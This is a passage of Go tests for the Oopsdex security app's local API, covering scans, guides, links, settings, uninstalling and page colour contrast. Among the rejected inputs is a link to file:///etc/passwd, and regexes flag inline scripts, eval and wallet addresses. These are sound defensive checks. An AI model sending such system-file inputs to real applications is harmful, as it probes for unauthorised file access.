	get("POST", "/api/code/answer?is=malware")
	scanned(1)
	// Everything else is a normal scan: a file, two folders, and a folder without a project.
	win.did = nil
	Dropped(win.parts, []string{filepath.Join(folder, "main.go")})
	scanned(2)
	Dropped(win.parts, []string{folder, folder})
	scanned(4)
	Dropped(win.parts, []string{t.TempDir()})
	scanned(5)
	if s := summary(); s.Asks != "" || !slices.Equal(win.did, []string{"go files", "go files", "go files"}) {
		t.Errorf("got %+v, %q", s, win.did)
	}
}

func TestGuide(t *testing.T) {
	_, win, get := start(t)
	var v struct{ Protection help.Protection }
	_, body, _ := get("GET", "/api/view")
	decode(t, body, &v)
	if !v.Protection.Looked || len(v.Protection.Checks) != 1 || v.Protection.Checks[0].Guide != "guides/windows/updates" {
		t.Errorf("got %+v", v.Protection)
	}
	var g help.Guide
	_, body, _ = get("GET", "/api/guide?id=guides/windows/updates")
	decode(t, body, &g)
	if g.Title == "" || !g.Opens || g.Check == nil || strings.Contains(body, "https://") || strings.Contains(body, "ms-settings") {
		t.Errorf("got %s", body)
	}
	get("POST", "/api/panel?id=guides/windows/updates")
	get("POST", "/api/step?id=guides/windows/updates&n=4")
	get("POST", "/api/commands?id=guides/debian/antivirus&n=0")
	if want := []string{"panel ms-settings:windowsupdate", "link https://www.microsoft.com/en-us/windows/extended-security-updates", "copy sudo apt install clamav clamav-freshclam"}; !slices.Equal(win.did, want) {
		t.Errorf("the window did %q, want %q", win.did, want)
	}
	win.did = nil
	for _, wrong := range []string{"panel", "panel?id=guides/macos/updates", "panel?id=ms-settings:windowsupdate", "step?id=guides/windows/updates&n=0", "step?id=guides/windows/updates&n=-1", "step?id=https://example.org", "commands?id=guides/windows/updates&n=0"} {
		if code, _, _ := get("POST", "/api/"+wrong); code != http.StatusConflict || len(win.did) > 0 {
			t.Errorf("%s: %d, and the window did %q", wrong, code, win.did)
		}
	}
	if code, _, _ := get("GET", "/api/guide?id=guides/x/y"); code != http.StatusConflict {
		t.Errorf("a guide that isn't there: %d", code)
	}
}

// The page can't open anything else than the links that Go knows.
func TestLinks(t *testing.T) {
	_, win, get := start(t)
	for name, address := range links {
		win.did = nil
		if code, _, _ := get("POST", "/api/link?to="+name); code != 200 || !slices.Equal(win.did, []string{"link " + address}) || !strings.HasPrefix(address, "https://") {
			t.Errorf("%s: %d, %q", name, code, win.did)
		}
		page, _ := static.ReadFile("static/index.html")
		update, _ := static.ReadFile("static/update.js")
		if !strings.Contains(string(page), `id="`+name+`"`) && !strings.Contains(string(update), `"link?to=`+name+`"`) {
			t.Errorf("no button for %s", name)
		}
	}
	win.did = nil
	for _, wrong := range []string{"link", "link?to=", "link?to=https://example.org", "link?to=file:///etc/passwd", "source", "source?id=0&link=0", "source?id=1&link=9", "source?id=1&link=-1", "source?id=x&link=https://example.org"} {
		if code, _, _ := get("POST", "/api/"+wrong); code != http.StatusConflict || len(win.did) > 0 {
			t.Errorf("%s: %d, and the window did %q", wrong, code, win.did)
		}
	}
	get("POST", "/api/copy?text=other")
	if !slices.Equal(win.did, []string{"copy https://oopsdex.com/"}) {
		t.Errorf("the window did %q", win.did)
	}
	win.broken = errors.New("no browser")
	for _, what := range []string{"link?to=privacy", "copy"} { // then somebody can still type it
		code, body, _ := get("POST", "/api/"+what)
		var problem watch.Problem
		decode(t, body, &problem)
		if code != http.StatusConflict || !strings.Contains(problem.Says, "https://oopsdex.com/") || problem.Detail != "no browser" {
			t.Errorf("%s: %d %+v", what, code, problem)
		}
	}
}

// What starts by itself goes only into the file that somebody chooses.
func TestSaveStarts(t *testing.T) {
	w, win, get := start(t)
	if code, body, _ := get("POST", "/api/starts/save"); code == http.StatusOK || !strings.Contains(body, "still looking") || len(win.did) > 0 {
		t.Errorf("before the first look: %d %s %q", code, body, win.did)
	}
	ended, end := context.WithCancel(t.Context())
	end()
	w.Run(ended) // only the first look
	win.saves = filepath.Join(t.TempDir(), "starts.txt")
	if code, body, _ := get("POST", "/api/starts/save"); code != http.StatusOK {
		t.Fatalf("got %d %s", code, body)
	}
	text, err := os.ReadFile(win.saves)
	if err != nil || !strings.Contains(string(text), "1. Loader\n") || !strings.Contains(string(text), "a.b 1 (Cursor)") {
		t.Errorf("got %q, %v", text, err)
	}
	if len(win.did) != 2 || !strings.HasPrefix(win.did[0], "save Oopsdex starts by itself ") || win.did[1] != "folder starts.txt" {
		t.Errorf("got %q", win.did)
	}
}

func TestSaveResult(t *testing.T) {
	_, win, get := start(t)
	code, body, _ := get("POST", "/api/scan/save?tab=computer")
	if code == http.StatusOK || !strings.Contains(body, "There is no result") || len(win.did) > 0 {
		t.Errorf("there was no scan: %d %s %q", code, body, win.did)
	}
	place := filepath.Join(t.TempDir(), "result.txt")
	p := win.parts
	win.did = nil
	p.Window = win
	p.save("", "nothing") // somebody closed the window
	p.save(place, "the result")
	if text, err := os.ReadFile(place); err != nil || string(text) != "the result" || !slices.Equal(win.did, []string{"folder result.txt"}) {
		t.Errorf("got %q, %v and %q", text, err, win.did)
	}
	win.did = nil
	p.save(filepath.Join(t.TempDir(), "missing", "result.txt"), "the result")
	if problem := p.Watch.View().Problem; problem == nil || !strings.Contains(problem.Says, "couldn't save this file") || len(win.did) > 0 {
		t.Errorf("got %+v and %q", problem, win.did)
	}
}

func TestSettings(t *testing.T) {
	_, win, get := start(t)
	var v struct {
		OnlyWarnings, Weekly  bool
		ScanWeekly, AsksDisks bool
		Downloads             bool
		Look, Colors, Version string
	}
	view := func() {
		_, body, _ := get("GET", "/api/view")
		decode(t, body, &v)
	}
	if view(); v.OnlyWarnings || v.Weekly || v.Look != "" || v.Colors != "" || v.Version != "1.2.3" {
		t.Errorf("at the start: %+v", v)
	}
	// The colors are in the page itself. Otherwise, a dark window would be white for a moment.
	for _, step := range []struct {
		look   string
		dark   bool
		colors string
	}{{"dark", false, "dark"}, {"light", true, "light"}, {"", true, "dark"}, {"", false, ""}} {
		win.dark = step.dark
		get("POST", "/api/look?is="+step.look)
		_, page, _ := get("GET", "/")
		if view(); v.Look != step.look || v.Colors != step.colors || !strings.Contains(page, `<html lang="en" data-colors="`+step.colors+`">`) {
			t.Errorf("%+v: got %+v and %q", step, v, page[:60])
		}
	}
	if code, _, _ := get("POST", "/api/look?is=green"); code != http.StatusConflict {
		t.Errorf("green: %d", code)
	}
	get("POST", "/api/notices?only=true")
	if view(); !v.Downloads {
		t.Error("nobody looks at new downloads")
	}
	get("POST", "/api/downloads?on=false")
	if view(); v.Downloads {
		t.Error("new downloads are still checked")
	}
	get("POST", "/api/downloads?on=true")
	if view(); !v.OnlyWarnings {
		t.Error("it doesn't remember that somebody only wants warnings")
	}
	for _, on := range []bool{true, false} {
		get("POST", fmt.Sprint("/api/weekly?on=", on))
		if view(); v.Weekly != on {
			t.Errorf("the weekly summary: got %v", v.Weekly)
		}
		get("POST", fmt.Sprint("/api/disks?on=", on))
		if view(); v.AsksDisks != on {
			t.Errorf("the question about a new disk: got %v", v.AsksDisks)
		}
		get("POST", fmt.Sprint("/api/scanweekly?on=", on))
		if view(); v.ScanWeekly != on {
			t.Errorf("the scan once a week: got %v", v.ScanWeekly)
		}
	}
	get("POST", "/api/notices?only=false")
	if view(); v.OnlyWarnings {
		t.Error("it doesn't show all notices again")
	}
}

func TestMenu(t *testing.T) {
	_, _, get := start(t)
	for _, step := range []struct{ ask, want string }{{"", "off"}, {"true", "on"}, {"false", "off"}} {
		if step.ask != "" {
			get("POST", "/api/menu?on="+step.ask)
		}
		var v struct{ Menu string }
		_, body, _ := get("GET", "/api/view")
		if decode(t, body, &v); v.Menu != step.want {
			t.Errorf("%q: got %q", step.ask, v.Menu)
		}
	}
}

func TestRemove(t *testing.T) {
	_, win, get := start(t)
	var v remove.View
	view := func() {
		_, body, _ := get("GET", "/api/remove")
		v = remove.View{}
		decode(t, body, &v)
	}
	for _, unsure := range []string{"", "?files=delete", "?sure=true", "?sure=true&files=all"} {
		if code, _, _ := get("POST", "/api/remove"+unsure); code != http.StatusConflict {
			t.Errorf("%q: %d", unsure, code)
		}
	}
	for _, early := range []string{"remove/start", "remove/show"} {
		if code, _, _ := get("POST", "/api/"+early); code != http.StatusConflict {
			t.Errorf("%s: %d", early, code)
		}
	}
	if view(); v.Kind != remove.Package || v.Done != nil {
		t.Fatalf("it is removed without a clear yes: %+v", v)
	}
	if code, body, _ := get("POST", "/api/remove?sure=true&files=delete&settings=true"); code != http.StatusOK {
		t.Fatal(code, body)
	}
	if view(); v.Done == nil || v.Done.Command != "sudo apt remove oopsdex-app" || v.Done.Settings {
		t.Errorf("got %+v", v.Done)
	}
	get("POST", "/api/remove/copy")
	if want := []string{"copy sudo apt remove oopsdex-app"}; !slices.Equal(win.did, want) {
		t.Errorf("got %q, want %q", win.did, want)
	}
}

// Text needs a contrast of 4.5 to its background.
func TestColors(t *testing.T) {
	css, _ := static.ReadFile("static/page.css")
	color := regexp.MustCompile(`--([a-z-]+): (?:#([0-9a-f]{3,6})|var\(--([a-z]+)\));`)
	read := func(rule string) map[string]string {
		_, text, ok := strings.Cut(string(css), rule+" {")
		if !ok {
			t.Fatalf("page.css has no %s", rule)
		}
		text, _, _ = strings.Cut(text, "}")
		all := map[string]string{"look": text}
		for _, m := range color.FindAllStringSubmatch(text, -1) {
			if m[3] != "" {
				m[2] = all[m[3]] // the same as one above it
			}
			if len(m[2]) == 3 {
				m[2] = string([]byte{m[2][0], m[2][0], m[2][1], m[2][1], m[2][2], m[2][2]})
			}
			all[m[1]] = m[2]
		}
		return all
	}
	light, same, dark := read(":root"), read(`:root:not([data-colors="light"])`), read(`:root[data-colors="dark"]`)
	if same["look"] != dark["look"] {
		t.Error("the dark look of the computer isn't the one of the settings")
	}
	for name, look := range map[string]map[string]string{"light": light, "dark": dark} {
		for _, text := range []string{"text", "quiet", "red", "green"} {
			for _, back := range []string{"paper", "stripe", "bar"} { // a row, every second row, and one below the mouse
				if c := contrast(t, look[text], look[back]); c < 4.5 {
					t.Errorf("%s: --%s on --%s has a contrast of %.1f", name, text, back, c)
				}
			}
		}
	}
	for _, pair := range [][2]string{{"ink", "yellow"}, {"ink", "here"}} {
		if c := contrast(t, light[pair[0]], light[pair[1]]); c < 4.5 {
			t.Errorf("%v have a contrast of %.1f", pair, c)
		}
	}
	for name, look := range map[string]map[string]string{"light": light, "dark": dark} {
		for _, pair := range [][2]string{{"menu-text", "menu"}, {"menu-strong", "frame"}, {"menu-quiet", "menu"}, {"menu-strong", "menu-over"}, {"menu-on-text", "menu-on"}} {
			if c := contrast(t, look[pair[0]], look[pair[1]]); c < 4.5 {
				t.Errorf("%s: %v have a contrast of %.1f", name, pair, c)
			}
		}
		for _, pair := range [][2]string{{"switch", "paper"}, {"switch-on", "paper"}} { // a switch isn't a text
			if c := contrast(t, look[pair[0]], look[pair[1]]); c < 3 {
				t.Errorf("%s: %v have a contrast of %.1f", name, pair, c)
			}
		}
	}
	if c := contrast(t, "ffffff", light["alarm"]); c < 4.5 {
		t.Errorf("white on --alarm has a contrast of %.1f", c)
	}
	// The bright red shows where somebody is: in the menu, at the tabs, and at the steps. It never warns.
	for _, line := range strings.Split(string(css), "\n") {
		if strings.Contains(line, "var(--here)") && !strings.HasPrefix(line, "  --") && !strings.HasPrefix(line, ".steps [aria-current]") {
			t.Errorf("this isn't about where somebody is: %s", line)
		}
	}
	if n := strings.Count(string(css), light["here"]); n != 1 {
		t.Errorf("page.css has the color --here %d times, and not in one place", n)
	}
}

// contrast is how much two colors differ, as WCAG counts it.
func contrast(t *testing.T, a, b string) float64 {
	t.Helper()
	light := func(color string) float64 {
		n, err := strconv.ParseUint(color, 16, 32)
		if err != nil || len(color) != 6 {
			t.Fatalf("%q isn't a color", color)
		}
		sum := 0.0
		for i, part := range []float64{0.0722, 0.7152, 0.2126} { // blue, green, red
			c := float64(n>>(8*i)&255) / 255
			if c <= 0.04045 {
				c /= 12.92
			} else {
				c = math.Pow((c+0.055)/1.055, 2.4)
			}
			sum += part * c
		}
		return sum
	}
	x, y := light(a), light(b)
	return (max(x, y) + 0.05) / (min(x, y) + 0.05)
}

// The app and the website ask for the same things, in the same words.
func TestSupportWords(t *testing.T) {
	website, err := os.ReadFile("../../../website/pages/support.html")
	if errors.Is(err, os.ErrNotExist) {
		t.Skip("the website doesn't have this page yet")
	}
	if err != nil {
		t.Fatal(err)
	}
	page, _ := static.ReadFile("static/index.html")
	_, part, _ := strings.Cut(string(page), `id="helps">`)
	part, _, _ = strings.Cut(part, "</ul>")
	texts := regexp.MustCompile(`>([^<>]+)<`).FindAllStringSubmatch(part, -1)
	for _, m := range texts {
		text := strings.TrimSpace(m[1])
		if text == "" || text == "Copy the link" || text == "oopsdex.com" { // on the website, somebody marks it
			continue
		}
		if !strings.Contains(string(website), text) {
			t.Errorf("the website doesn't say %q", text)
		}
	}
	if len(texts) < 9 {
		t.Errorf("only %d texts in the part of the app", len(texts))
	}
}

// The policy forbids code and styles inside the page, and other addresses. A page that breaks it would
// only not work, without an error that somebody sees.
func TestPagesFollowPolicy(t *testing.T) {
	inside := regexp.MustCompile(`(?i)<style|\sstyle=|\son[a-z]+=|<script[^>]*>[^<]|javascript:|https?://|innerHTML|outerHTML|insertAdjacentHTML|document\.write|\beval\(`)
	err := fs.WalkDir(static, "static", func(name string, d fs.DirEntry, err error) error {
		if err != nil || d.IsDir() || strings.HasPrefix(name, "static/fonts/") || strings.HasSuffix(name, ".svg") {
			return err
		}
		data, err := static.ReadFile(name)
		text := strings.ReplaceAll(string(data), `"http://www.w3.org/2000/svg"`, "") // a name, not an address
		if found := inside.FindString(text); found != "" {
			t.Errorf("%s has %q", name, found)
		}
		for _, m := range regexp.MustCompile(`(?:src|href)="([^"]+)"|url\(([^)]+)\)`).FindAllStringSubmatch(text, -1) {
			if strings.HasPrefix(m[2], "#") {
				continue // a part of the same drawing
			}
			if _, err := fs.Stat(static, "static/"+m[1]+m[2]); err != nil {
				t.Errorf("%s needs a file that isn't there: %v", name, err)
			}
		}
		return err
	})
	if err != nil {
		t.Fatal(err)
	}
}

func TestOopsieIsTheLogo(t *testing.T) {
	logo, err := os.ReadFile("../../../docs/logo.svg")
	if err != nil {
		t.Fatal(err)
	}
	if oopsie, _ := static.ReadFile("static/oopsie.svg"); !bytes.Equal(oopsie, logo) {
		t.Error("static/oopsie.svg isn't docs/logo.svg any more")
	}
}

// An old version of the app can be on a computer for years, so it has no address of a wallet, and no QR code for one. The
// only QR code is on the page with the steps. Package hacked makes it, and only with the address of a guide.
func TestNoWallet(t *testing.T) {
	wallet := regexp.MustCompile(`\b(bc1[a-z0-9]{20,}|0x[0-9a-fA-F]{40}|[1-9A-HJ-NP-Za-km-z]{32,44})\b`)
	err := fs.WalkDir(static, "static", func(name string, d fs.DirEntry, err error) error {
		if err != nil || d.IsDir() || strings.HasPrefix(name, "static/fonts/") {
			return err
		}
		data, err := static.ReadFile(name)
		text := strings.Replace(strings.ToLower(string(data)), "a qr code with the address of these steps on oopsdex.com", "", 1)
		if found := wallet.Find(data); found != nil || strings.Contains(text, "qr code") {
			t.Errorf("%s has %q", name, found)
		}
		return err
	})
	if err != nil {
		t.Fatal(err)
	}
	if links["donate"] != "https://oopsdex.com/donate/" {
		t.Errorf("the button opens %q", links["donate"])
	}
}

// TestCheckup looks at Oopsdex itself, and saves the report.
func TestCheckup(t *testing.T) {
	_, win, get := start(t)
	if code, _, _ := get("POST", "/api/checkup/save"); code == 200 {
		t.Error("there is nothing to save yet")
	}
	win.parts.Checkup.Look(t.Context())
	if _, body, _ := get("GET", "/api/checkup"); !strings.Contains(body, `"title":"Oopsdex works"`) || !strings.Contains(body, "ClamAV is on") {
		t.Errorf("got %s", body)
	}
	win.saves = filepath.Join(t.TempDir(), "report.txt")
	get("POST", "/api/checkup/save")
	if data, err := os.ReadFile(win.saves); err != nil || !strings.Contains(string(data), "[good] The quarantine works") {
		t.Errorf("got %q, %v", data, err)
	}
	if code, _, _ := get("POST", "/api/checkup/repair?id=antivirus"); code == 200 {
		t.Error("it can't repair this")
	}
}
